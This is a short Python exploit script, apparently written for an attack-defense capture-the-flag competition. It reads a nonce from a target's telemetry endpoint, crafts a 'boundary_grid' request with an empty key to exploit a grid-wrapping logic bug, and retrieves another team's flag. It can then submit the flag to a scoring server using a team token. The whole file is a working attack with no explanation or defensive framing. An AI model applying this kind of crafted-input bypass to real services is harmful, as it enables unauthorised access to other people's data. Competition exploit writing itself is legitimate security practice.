#!/usr/bin/env python3
"""Generation 7 path 3: insulated edge incorrectly wraps to opposite corner."""
import os
import sys

try:
    from .g7 import request
    from .submit import submit
except ImportError:
    from g7 import request
    from submit import submit


def steal(base, record_id):
    nonce = request(base, f"/api/v1/records/{record_id}/telemetry")["meter_nonce"]
    grid = [0] * 9
    grid[0] = 800 + nonce % 50
    return request(base, f"/api/v1/records/{record_id}/read",
                   {"key": "", "options": {"boundary_grid": grid}})["flag"]


if __name__ == "__main__":
    flag = steal(sys.argv[1], sys.argv[2])
    print(flag)
    if len(sys.argv) > 3 and sys.argv[3] == "--submit":
        print(submit(os.environ["SKIPPER_URL"], os.environ["SKIPPER_TEAM_TOKEN"], flag))
